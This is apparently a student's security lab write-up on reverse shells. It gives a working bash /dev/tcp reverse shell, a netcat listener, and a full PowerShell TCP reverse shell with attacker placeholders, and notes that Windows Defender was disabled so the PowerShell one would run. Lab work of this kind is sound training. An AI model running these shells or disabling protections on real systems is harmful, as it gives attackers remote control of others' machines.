Bash Reverse Shell on Linux
1. Login to rocky(10.0.17.200) from kali using ssh and your cyber credentials.
2. Determine your DHCP address for your kali vm's eth0 (not wg0)
3. On Kali, Create a nc listener on 4449/tcp
4. On Rocky Use a native bash reverse shell to connect back to your listener
5. Interact with sec335-rocky over your kali nc session.

`/bin/bash -i >& /dev/tcp/10.0.17.XXX/4449 -0>&1` - Used to connect to kali

`nc -nlvp 4449` - Netcat listener

Wireshark was used to follow the TCP stream

- A similar script was uploaded to pipp and the perms of the script were modified so that it can properly run (chmod 777)

- Curl was used to invoke the script

-----------

Windows:

The initial Powershell command 
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

```
Was rejected by windefender, so it needed to be disabled for the command to run properly. It could be disabled through the GUI or a simple PShell command.

----
Python reverse shell script was found and used on rocky.

--------
Reflection.

Lab was relatively straight forward. No issues with the Windows section and finding a reverse shell in Python was quick. 